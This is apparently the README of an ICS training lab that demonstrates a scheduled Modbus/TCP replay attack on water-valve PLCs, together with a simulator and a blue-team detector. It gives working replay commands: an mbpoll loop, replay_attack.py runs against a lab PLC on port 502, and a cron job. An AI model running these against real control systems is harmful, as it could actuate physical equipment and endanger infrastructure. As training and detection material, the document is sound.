# Scenario 11 — Modbus/TCP Replay Attack (scripted, scheduled demo)

A small, self-contained demonstration of the **replay attack on water
transmission valves** from the Scenario 11 lab guide. It answers the question
"*can this be done with a script and a little scheduler?*" — **yes**, and this
is a clean, safe, observable way to do it.

Modbus/TCP has **no message authentication and no anti-replay protection**
(no sequence number, nonce or timestamp an endpoint validates). So a recorded,
legitimate *valve-open* write can simply be re-sent over a fresh TCP session and
the PLC obeys it. This demo turns that single write into the "replayed
repeatedly" behaviour the scenario describes, and shows the blue-team side
detecting it.

> ⚠️ **Authorized, isolated ICS/OT training labs only.** Replayed valve commands
> actuate real equipment. The attack tool refuses non-loopback targets unless
> you explicitly pass `--i-am-authorized`. Never point this at production or
> shared OT.

## Why a script + scheduler (vs. `tcpreplay`)

The lab guide's "one technical gotcha" applies here too: plain `tcpreplay`
**does not work** because the PLC's TCP stack rejects blindly-blasted packets
(wrong sequence numbers / handshake → RST). The reliable method is an
**application-layer replay** — re-issue the decoded command over a *fresh, valid
TCP session*. That is exactly what this script does, once per scheduled tick.

The guide shows the manual version:

```bash
while true; do mbpoll -m tcp -a 1 -0 -t 0 -r 5 192.168.10.50 1; sleep 2; done
```

This project is the maintained, safer equivalent: config-driven target, a real
scheduler (interval / jitter / count / duration), dry-run, a loopback safety
guard, and optional baseline restore — plus a simulated PLC so it runs with no
hardware.

## What's in here

| File | Role | Team |
|------|------|------|
| `plc_valve_sim.py` | Simulated M221-style PLC: valve coil, tank register, fill/drain physics, high/low alarms. Logs every write as JSON. | target |
| `replay_attack.py` | **The scheduled replay tool.** Replays a decoded command, a captured hex frame, or a pcap write, on an interval. | red |
| `replay_detector.py` | Tails the PLC write log and alerts on replay fingerprints (repeated identical writes, non-HMI writer, source-port churn). | blue |
| `hmi_client.py` | Legitimate operator station: polls state, issues *legit* valve commands (the baseline an attacker captures). | blue |
| `run_demo.sh` | Orchestrates all of the above on loopback for a one-command demo. | — |
| `modbus_tcp.py` | Shared, dependency-free Modbus/TCP frame build/parse. | — |

No external packages required (Python 3.8+ stdlib). `scapy` is optional, only
for `--pcap`.

## Quick start — the whole scenario in one command

```bash
cd scenario-11-modbus-replay
./run_demo.sh
```

You'll see: the PLC start → the detector start → **one legitimate valve-open**
(the traffic an attacker captures) → a **scheduled replay burst** → the tank
level climbing to a **HIGH ALARM** while `[ALERT R1]` / `[ALERT R3]` fire.

Tune it: `REPLAYS=12 INTERVAL=1 ./run_demo.sh`.

## Run the pieces manually (4 terminals)

```bash
# 1) target PLC
python3 plc_valve_sim.py --port 5020

# 2) blue-team detector
python3 replay_detector.py --log plc_writes.log --hmi-ip 127.0.0.1 --valve-coil 5

# 3) (optional) legit operator baseline + the capture target
python3 hmi_client.py --port 5020 --poll 2          # live polling
python3 hmi_client.py --port 5020 --open            # one legit valve-open

# 4) the scheduled replay (maps to the guide's decoded FC05, coil 5, value ON)
python3 replay_attack.py --target 127.0.0.1 --port 5020 \
        --func coil --address 5 --value on \
        --interval 2 --count 10 --restore
```

## The replay tool — three ways to supply the captured command

Mirrors the guide's Phase 2 ("identify & isolate the valve-open command"):

```bash
# a) decoded values straight from Wireshark (FC / address / value)
python3 replay_attack.py --func coil --address 5 --value on

# b) the captured Modbus frame as hex (PDU replayed byte-for-byte,
#    only the MBAP transaction id is re-stamped per session)
python3 replay_attack.py --frame 00000000000601050005ff00

# c) a real capture — extract the first Modbus write from a pcap (needs scapy)
python3 replay_attack.py --pcap valve_flow.pcap
```

Scheduler flags: `--interval`, `--jitter`, `--count`, `--duration`, `--once`.
Safety/util flags: `--dry-run`, `--restore`, `--i-am-authorized`, `--timeout`.

## Pointing at a real lab PLC (M221) instead of the simulator

In an **isolated, authorized** lab, target the real device on port 502:

```bash
python3 replay_attack.py --target 192.168.10.50 --port 502 \
        --func coil --address 5 --value on \
        --interval 2 --duration 30 --restore --i-am-authorized
```

`--restore` commands the valve closed on exit to return toward baseline (Section
9 cleanup). You still capture and decode the real command with
Wireshark/tshark exactly as in the guide.

## The blue-team detector (guide Section 10, made runnable)

`replay_detector.py` implements the guide's detection ideas as live rules over
the PLC write log:

- **R1 — repeated identical writes.** Same `(source, func, address, value)`
  ≥ `--count` times within `--window` seconds. This is the Suricata rule from
  the guide (`function 5; threshold count 3, seconds 10`).
- **R2 — non-HMI writer.** A valve-coil write from a source IP that is not the
  known HMI (`--hmi-ip`). *Fires on a segmented lab where attacker ≠ HMI; on the
  loopback demo both are `127.0.0.1`, so R2 stays quiet by design.*
- **R3 — source-port churn.** Many fresh source ports to the PLC in the window —
  the signature of a looped `mbpoll` / `tcpliveplay` opening new sessions.

On a real network you'd feed the same detections from `tshark`/Zeek/Suricata;
here the simulator's write log stands in for that telemetry so the rules are
demonstrable offline.

## Mapping to the lab guide phases

| Guide phase | Here |
|-------------|------|
| Phase 1 — capture legit write | `hmi_client.py --open` (or a real tshark capture) |
| Phase 2 — decode FC/addr/value | `--func/--address/--value`, `--frame`, or `--pcap` |
| Phase 3 — replay repeatedly | `replay_attack.py` scheduler |
| Phase 4 — observe impact | `plc_valve_sim.py` tank oscillation + HIGH/LOW alarms |
| Section 9 — cleanup/restore | `--restore` |
| Section 10 — detection | `replay_detector.py` (R1/R2/R3) |

## Alternative schedulers

The tool has its own scheduler (recommended — controllable, with clean Ctrl+C
and `--restore`). If you specifically want an OS scheduler for the exercise:

```bash
# cron: replay once a minute (single-shot each fire)
* * * * * cd /path/to/scenario-11-modbus-replay && \
  python3 replay_attack.py --once --func coil --address 5 --value on \
  --target 192.168.10.50 --port 502 --i-am-authorized

# systemd timer: a --once ExecStart on an OnUnitActiveSec=2s timer
# watch -n2: watch -n2 'python3 replay_attack.py --once ...'
```

## Safety checklist (from the guide)

- Isolated lab VLAN and the lab PLC only — never production/shared OT.
- Record a baseline valve/tank state before starting; restore in cleanup.
- Confirm repeatedly cycling the valve won't damage the bench/rig.
- The tool refuses non-loopback targets without `--i-am-authorized`.
